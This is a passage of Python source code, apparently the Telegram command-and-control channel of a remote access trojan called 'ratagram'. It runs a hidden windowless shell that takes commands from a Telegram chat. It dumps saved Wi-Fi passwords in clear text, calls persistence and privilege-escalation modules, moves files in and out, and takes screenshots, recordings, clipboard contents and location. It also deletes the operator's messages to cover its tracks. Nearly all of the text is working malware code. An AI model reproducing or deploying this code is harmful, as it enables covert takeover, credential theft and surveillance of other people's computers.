    """

    def __init__(self, program="cmd.exe"):
        self.program = program
        self.lock = threading.Lock()
        self.buffer = bytearray()
        self.seq = 0
        # The setup goes in the /K command string, not down the pipe: cmd prints
        # its first prompt and echoes the first line it reads before any setup
        # line has taken effect, which put `C:\path>command` in the answer.
        self.proc = subprocess.Popen(
            [program, "/Q", "/K", "@echo off&prompt [ratagram]$G"],
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            cwd=os.getcwd(),
            bufsize=0,
            creationflags=CREATE_NO_WINDOW,
        )
        self.pid = self.proc.pid
        self.reader = threading.Thread(target=self._drain, daemon=True)
        self.reader.start()

    def _drain(self):
        handle = self.proc.stdout.fileno()
        while True:
            try:
                chunk = os.read(handle, 65536)
            except (OSError, ValueError):
                break
            if not chunk:
                break
            with self.lock:
                # A command that floods output must not grow this without bound.
                if len(self.buffer) < 8 * 1024 * 1024:
                    self.buffer.extend(chunk)

    def alive(self):
        return self.proc.poll() is None

    def run(self, command, timeout=None):
        timeout = SHELL_TIMEOUT if timeout is None else timeout
        if not self.alive():
            return "the shell has exited; send `open cmd` for a new one"
        with self.lock:
            self.seq += 1
            token = "ratagram-%d-%d-done" % (os.getpid(), self.seq)
            # Everything already buffered predates this command: the shell's
            # banner, the prompt, leftover line endings. Ignore it rather than
            # clearing, which would race the reader thread for the banner.
            start = len(self.buffer)
        try:
            # Two lines, not `command & echo token`: welding the sentinel onto
            # the operator's line would change what their command means.
            self.proc.stdin.write((command + "\r\n").encode("utf-8", "replace"))
            self.proc.stdin.write(("echo " + token + "\r\n").encode("ascii"))
            self.proc.stdin.flush()
        except (OSError, ValueError) as exc:
            return "the shell is gone: %s" % exc

        marker = token.encode("ascii")
        deadline = time.time() + timeout
        answer = None
        while time.time() < deadline:
            with self.lock:
                index = self.buffer.find(marker, start)
                if index >= 0:
                    answer = bytes(self.buffer[start:index])
                    del self.buffer[: index + len(marker)]
                    break
            if not self.reader.is_alive():
                break
            time.sleep(0.02)

        if answer is None:
            with self.lock:
                partial = bytes(self.buffer)
                self.buffer.clear()
            body = _decode(partial)
            if not self.alive() or not self.reader.is_alive():
                return (body + "\n[the shell exited]").strip()
            # A wedged shell cannot be resynchronised: this command's sentinel
            # may still arrive and would be read as the next command's answer.
            self.close()
            return (
                body + "\n[nothing after %gs, so the shell was killed; "
                "`open cmd` starts a fresh one]" % timeout
            ).strip()
        return _decode(answer)

    def close(self):
        if self.alive():
            try:
                self.proc.stdin.write(b"exit\r\n")
                self.proc.stdin.flush()
            except (OSError, ValueError):
                pass
            try:
                self.proc.wait(timeout=3)
            except subprocess.TimeoutExpired:
                pass
        if self.alive():
            # /T so programs the operator started from this shell go with it.
            run_command("taskkill /F /T /PID %d" % self.pid, timeout=20)
        try:
            self.proc.stdin.close()
        except (OSError, ValueError):
            pass


PROMPT_MARK = "[ratagram]>"


def _decode(data):
    text = data.decode("utf-8", "replace").replace("\r\n", "\n")
    # Only present if a command re-enabled echo; the marker is unique enough
    # that no real output loses anything.
    return text.replace(PROMPT_MARK, "").strip("\n")


def _shell_open():
    return _SHELL is not None and _SHELL.alive()


def cmd_shell_start():
    global _SHELL
    if _shell_open():
        return "a shell is already open (pid %d); `close cmd` ends it" % _SHELL.pid
    try:
        _SHELL = ShellSession()
    except OSError as exc:
        _SHELL = None
        return "could not start the shell: %s" % exc
    return (
        "shell open (pid %d), no window on the desktop\n"
        "messages now run inside it, so `cd` and `set` stick; `run <command>` "
        "stays one-off; `close cmd` or `exit` ends it" % _SHELL.pid
    )


def cmd_shell_exec(line):
    return _clip(_SHELL.run(line))


def cmd_open(rest):
    target = rest.strip().strip('"').strip("'")
    if not target:
        return "usage: open cmd | open <path|url>"
    if os.name != "nt":
        _out, code, _cut = run_command("xdg-open '%s'" % target, timeout=20)
        return "opened %s" % target if code == 0 else "could not open %s" % target
    import ctypes

    lowered = target.lower()
    if lowered in ("cmd", "shell", "cmd.exe"):
        return cmd_shell_start()
    # ShellExecuteW on a console program attaches it to this process's console,
    # which is the crash this replaced: closing that window killed the agent.
    if lowered in ("powershell", "pwsh") or os.path.basename(lowered) in (
        "cmd.exe",
        "powershell.exe",
        "pwsh.exe",
        "wt.exe",
    ):
        return (
            "the hidden shell is cmd only; use `run powershell -Command ...` "
            "for one-off PowerShell"
        )
    result = ctypes.windll.shell32.ShellExecuteW(None, "open", target, None, os.getcwd(), 1)
    if result <= 32:
        return "could not open %s (ShellExecute returned %s)" % (target, result)
    return "opened %s" % target


def cmd_close(rest):
    global _SHELL
    if not _shell_open():
        _SHELL = None
        return "nothing to close: no shell is open (`open cmd` starts one)"
    pid = _SHELL.pid
    _SHELL.close()
    _SHELL = None
    return "shell (pid %d) closed" % pid


def cmd_lock():
    if os.name != "nt":
        text, code, _cut = run_command(
            "loginctl lock-session 2>&1 || xdg-screensaver lock 2>&1", timeout=15
        )
        return "lock requested" if code == 0 else _clip(text)
    import ctypes

    if not ctypes.windll.user32.LockWorkStation():
        return "LockWorkStation failed (error %s)" % ctypes.windll.kernel32.GetLastError()
    return "workstation locked"


def cmd_wifi():
    if os.name != "nt":
        text, _code, _cut = run_command(
            "nmcli -t -f NAME,TYPE connection show 2>/dev/null", timeout=30
        )
        return _clip(text)
    text, _code, _cut = run_command("netsh wlan show profiles", timeout=60)
    names = []
    for line in text.splitlines():
        if "All User Profile" in line and ":" in line:
            names.append(line.split(":", 1)[1].strip())
    if not names:
        return "no saved Wi-Fi profiles\n%s" % _clip(text, 400)
    lines = []
    for name in names[:20]:
        if '"' in name:
            lines.append("%-28s (skipped: quote in name)" % name[:28])
            continue
        detail, _code, _cut = run_command(
            'netsh wlan show profile name="%s" key=clear' % name, timeout=30
        )
        key = ""
        for line in detail.splitlines():
            if "Key Content" in line and ":" in line:
                key = line.split(":", 1)[1].strip()
        lines.append("%-28s %s" % (name[:28], key or "(no key stored / needs admin)"))
    return _clip("\n".join(lines))


def cmd_persist(rest):
    try:
        import ratagram_persist as persistence
    except Exception as exc:  # noqa: BLE001
        return "persistence module unavailable: %s" % exc

    tokens = rest.split()
    action = tokens[0].lower() if tokens else "status"
    known = ("install", "add", "uninstall", "remove", "status")
    if action not in known:
        # `persist run_key` is the obvious thing to type, so a method name in
        # the action slot means "install that method" instead of a usage error.
        try:
            method_names = persistence.methods()
        except Exception:  # noqa: BLE001
            method_names = []
        if action in method_names:
            tokens = ["install", action] + tokens[1:]
            action = "install"
        else:
            return (
                "usage: persist [install|status|uninstall] [method] [name]\n"
                "methods: %s" % ", ".join(method_names)
            )
    method = tokens[1].lower() if len(tokens) > 1 else ""
    name = tokens[2] if len(tokens) > 2 else persistence.DEFAULT_NAME

    try:
        if action in ("install", "add"):
            if method:
                # install() returns 2-tuples, install_best() 3-tuples; unpacking
                # them with one shape is what produced a false "failed" report.
                ok, message = persistence.install(method, name)
                return "%s: %s - %s\n\n%s" % (
                    method,
                    "OK" if ok else "FAILED",
                    message,
                    persistence.format_status(name),
                )
            lines = []
            for entry_method, ok, message in persistence.install_best(name):
                lines.append(
                    "%s: %s - %s" % (entry_method, "OK" if ok else "failed", message)
                )
            return "\n".join(lines) + "\n\n" + persistence.format_status(name)
        if action in ("uninstall", "remove"):
            lines = []
            for entry_method, ok, message in persistence.uninstall(name):
                lines.append(
                    "%s: %s - %s" % (entry_method, "OK" if ok else "failed", message)
                )
            return "\n".join(lines) + "\n\n" + persistence.format_status(name)
        if action == "status":
            return persistence.format_status(name, key_path=persistence.RUN_KEY)
    except Exception as exc:  # noqa: BLE001 - a broken method must not kill the bot
        return "persist %s failed: %s" % (action, exc)
    return "usage: persist [install|status|uninstall] [method] [name]\nmethods: %s" % (
        ", ".join(persistence.methods())
    )


def cmd_privesc():
    try:
        import ratagram_privesc
    except Exception as exc:  # noqa: BLE001
        return "privesc module unavailable: %s" % exc
    try:
        return _clip(ratagram_privesc.report(), 4000)
    except Exception as exc:  # noqa: BLE001
        return "privesc check failed: %s" % exc


def cmd_run(rest):
    line = rest.strip()
    if not line:
        return "usage: run <command>"
    output, code, _cut = run_command(line, timeout=COMMAND_TIMEOUT)
    body = _clip(output)
    if code not in (0, None):
        return "%s\n[exit %s]" % (body, code)
    return body


def execute_command(command):
    line = command.strip()
    if not line:
        return ""
    verb, _, rest = line.partition(" ")
    rest = rest.strip()
    # Telegram clients capitalize the first letter of every message, so "Info"
    # has to reach the same handler as "info". Only the keyword is normalized;
    # the argument keeps its case because it is often a path.
    keyword = verb.lower()

    if keyword in ("help", "?", "commands", "menu"):
        return HELP_TEXT
    if keyword == "cd":
        return cmd_cd(rest)
    if keyword in ("ls", "dir"):
        return cmd_ls(rest)
    if keyword == "find":
        return cmd_find(rest)
    if keyword == "download":
        return cmd_download(rest) if rest else "usage: download <file>"
    if keyword == "get":
        return cmd_get(rest) if rest else "usage: get <url>"
    if keyword in ("zip", "archive"):
        return cmd_zip(rest)
    if keyword == "screenshot":
        return cmd_screenshot()
    if keyword in ("record", "rec"):
        return cmd_record(rest)
    if keyword in ("clip", "clipboard"):
        return cmd_clip()
    if keyword in ("msg", "popup"):
        return cmd_msg(rest)
    if keyword == "info":
        return cmd_info()
    if keyword == "location":
        return cmd_location()
    if keyword in ("ps", "procs", "processes"):
        return cmd_ps()
    if keyword == "kill":
        return cmd_kill(rest)
    # Bare `net` is the connection table; `net user` and friends stay shell
    # commands, which is why the rest has to be empty here.
    if keyword == "net" and not rest:
        return cmd_net()
    if keyword in ("users", "sessions"):
        return cmd_users()
    if keyword in ("drives", "disks"):
        return cmd_drives()
    if keyword in ("services", "service"):
        return cmd_services(rest)
    if keyword in ("tasks", "cron"):
        return cmd_tasks()
    if keyword in ("env", "environment"):
        return cmd_env()
    if keyword == "run":
        return cmd_run(rest)
    if keyword == "open":
        return cmd_open(rest)
    if keyword in ("close", "closecmd"):
        return cmd_close(rest)
    # `exit` means the shell when one is open; with none it stays an ordinary
    # command, which is what it always was.
    if keyword in ("exit", "quit") and _shell_open():
        return cmd_close(rest)
    if keyword == "lock":
        return cmd_lock()
    if keyword in ("wifi", "wlan"):
        return cmd_wifi()
    if keyword in ("persist", "persistence"):
        return cmd_persist(rest)
    if keyword in ("privesc", "elevate"):
        return cmd_privesc()

    if _shell_open():
        # That is the point of `open cmd`: a bare command belongs in the shell,
        # where its cwd and variables persist. `run` stays one-off.
        return cmd_shell_exec(line)
    return cmd_run(line)


# --------------------------------------------------------------------------- #
# Main loop
# --------------------------------------------------------------------------- #
def authorized(message):
    """Only the configured chat may control this host.

    The original code acted on every message it saw and used CHAT_ID purely as
    a place to send replies, so anyone who found the bot had remote code
    execution on the host.

    This must fail closed. Comparing only the chat id made an unset CHAT_ID
    match a message with no chat object at all, because ``str("") == ""``. An
    absent chat is never the configured chat, so both sides have to be
    non-empty before the comparison is meaningful.
    """
    if not CHAT_ID:
        return False
    chat = message.get("chat") or {}
    chat_id = str(chat.get("id", "")).strip()
    return bool(chat_id) and chat_id == CHAT_ID


def run_with_progress(text):
    """Run a command, acknowledging first if it turns out to be slow.

    One command at a time is deliberate: they share a working directory, so
    running them concurrently would corrupt `cd` for everything else. The cost
    is that a slow command blocks the channel, which is why it is announced
    rather than left silent.
    """
    box = {}

    def work():
        try:
            box["result"] = execute_command(text)
        except Exception as exc:  # a bad command must not stop the bot
            box["result"] = "command failed: %s" % exc

    worker = threading.Thread(target=work, daemon=True)
    worker.start()
    worker.join(SLOW_COMMAND_AFTER)
    if worker.is_alive():
        preview = text if len(text) <= 100 else text[:100] + "..."
        send_message("running: %s" % preview)
        worker.join()
    return box.get("result", "command failed: no result")


def handle_document(message):
    """Save a file the operator sends to the current directory.

    Telegram caps bot downloads at 20 MB, and the token has to be fetched as a
    separate getFile call because the update only carries a file_id.
    """
    document = message.get("document") or {}
    file_id = document.get("file_id")
    if not file_id:
        return
    name = safe_name(document.get("file_name"), "upload.bin")
    target = os.path.join(os.getcwd(), name)
    expected = int(document.get("file_size") or 0)
    if expected > MAX_DOWNLOAD:
        send_message("%s is %d bytes; refusing (limit %d)" % (name, expected, MAX_DOWNLOAD))
        return
    try:
        lookup = api("getFile", json={"file_id": file_id}, timeout=HTTP_TIMEOUT)
        info = lookup.json() or {}
        if not info.get("ok"):
            send_message("upload rejected: %s" % info.get("description", "unknown error"))
            return
        remote = (info.get("result") or {}).get("file_path")
        if not remote:
            send_message("upload rejected: no file path")
            return
        url = "https://api.telegram.org/file/bot%s/%s" % (TOKEN, remote)
        written = 0
        with requests.get(url, stream=True, timeout=HTTP_TIMEOUT) as response:
            if response.status_code != 200:
                send_message("upload failed: HTTP %s" % response.status_code)
                return
            with open(target, "wb") as handle:
                for block in response.iter_content(64 * 1024):
                    if not block:
                        continue
                    written += len(block)
                    if written > MAX_DOWNLOAD:
                        handle.close()
                        os.unlink(target)
                        send_message("upload aborted: larger than %d bytes" % MAX_DOWNLOAD)
                        return
                    handle.write(block)
    except (requests.RequestException, OSError, ValueError) as exc:
        send_message("upload failed: %s" % exc)
        return
    print("[%s] saved upload %r (%d bytes)"
          % (time.strftime("%H:%M:%S"), name, written), flush=True)
    send_message("saved %s (%d bytes) to %s" % (name, written, os.getcwd()))


def handle_updates(updates):
    highest = None
    for update in updates:
        highest = update.get("update_id", highest)
        message = update.get("message") or update.get("edited_message") or {}
        text = message.get("text")
        if not text and message.get("document"):
            if not authorized(message):
                print(
                    "ignored document from unauthorized chat %s"
                    % (message.get("chat", {}).get("id"))
                )
                continue
            delete_message(message.get("message_id"))
            print(
                "[%s] upload: %r"
                % (
                    time.strftime("%H:%M:%S"),
                    (message.get("document") or {}).get("file_name"),
                ),
                flush=True,
            )
            handle_document(message)
            continue
        if not text:
            continue
        if not authorized(message):
            # Log and ignore; never echo back to the stranger.
            print(
                "ignored message from unauthorized chat %s"
                % (message.get("chat", {}).get("id"))
            )
            continue
        delete_message(message.get("message_id"))
        # Logged with an explicit flush: stdout is block-buffered when the
        # channel writes to a file, so without it a redirected log stays empty
        # and there is no way to tell an idle bot from a dead one.
        print("[%s] run: %r" % (time.strftime("%H:%M:%S"), text[:200]), flush=True)
        reply = run_with_progress(text)
        print("[%s] done: %d bytes of reply"
              % (time.strftime("%H:%M:%S"), len(reply or "")), flush=True)
        send_message(reply)
    return highest


def _selftest(argv):
    """Exercise one path directly, for a host reachable only through the bot.

    `--selftest record 5` records five seconds and uploads it through the normal
    path, so capture -> mp4 -> Telegram can be checked from a shell on the target
    without asking the chat to send anything. `--selftest env` reports what
    recording would use on this host.
    """
    rest = argv[argv.index("--selftest") + 1:]
    action = rest[0].lower() if rest else ""
    if action == "record":
        seconds = rest[1] if len(rest) > 1 else "5"
        print(cmd_record(seconds), flush=True)
        return 0
    if action == "env":
        print("ffmpeg : %s" % (_find_ffmpeg() or "not found, using the built-in writer"))
        print("frozen : %s" % bool(getattr(sys, "frozen", False)))
        print("config : %s" % (_CONFIG_PATH or "not found at " + _config_default_path()))
        print("token  : %s" % ("set" if TOKEN else "missing or placeholder"))
        print("chat   : %s" % ("set" if CHAT_ID else "missing or placeholder"))
        print("log    : %s" % (_LOG_HANDLE.name if _LOG_HANDLE else _log_path()))
        try:
            import PIL

            print("pillow : %s" % getattr(PIL, "__version__", "present"))
        except ImportError:
            print("pillow : missing, screen capture unavailable")
        print("cwd    : %s" % os.getcwd())
        return 0
    print("usage: --selftest record [seconds] | --selftest env")
    return 2


def main():
    _setup_logging()
    if getattr(sys, "frozen", False):
        # A scheduled task starts with the system directory as its working
        # directory, so `ls` would list system32 and every relative path would
        # resolve somewhere unexpected. The payload's own folder is the sane
        # default, and it is also where the config file lives.
        try:
            os.chdir(os.path.dirname(os.path.abspath(sys.executable)))
        except OSError:
            pass
    if "--selftest" in sys.argv:
        return _selftest(sys.argv)
    if not TOKEN or not CHAT_ID:
        missing = [
            name
            for name, value in (("RATAGRAM_TG_TOKEN", TOKEN), ("RATAGRAM_TG_CHAT", CHAT_ID))
            if not value
        ]
        print("ratagram-tg cannot start: %s is not set" % ", ".join(missing))
        print("edit %s and start again" % (_CONFIG_PATH or _config_default_path()))
        if _CONFIG_PLACEHOLDERS:
            print(
                "placeholder values are still in place for: %s"
                % ", ".join(sorted(set(_CONFIG_PLACEHOLDERS)))
            )
        return 1

    # Two pollers on one bot get 409 Conflict from getUpdates and then race for
    # the same updates, which looks exactly like a channel that has stopped
    # working. Hold a named mutex so a persisted copy and a manual start can
    # never both run.
    lock = None
    try:
        from ratagram_persist import SingleInstance

        lock = SingleInstance("RatagramTelegram")
        if not lock.acquire():
            print("another ratagram-tg instance is already polling this bot")
            return 1
    except Exception as exc:  # noqa: BLE001 - never block the channel on this
        print("single-instance check unavailable: %s" % exc)

    print("Ratagram telegram channel started", flush=True)
    offset = None
    while True:
        try:
            updates = get_updates(offset)
            if updates:
                highest = handle_updates(updates)
                if highest is not None:
                    offset = highest + 1
        except KeyboardInterrupt:
            return 0
        except Exception as exc:
            # The original loop let any exception escape and kill the process.
            print("poll error: %s" % exc)
            time.sleep(ERROR_BACKOFF)
            continue
        time.sleep(1)


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        sys.exit(0)
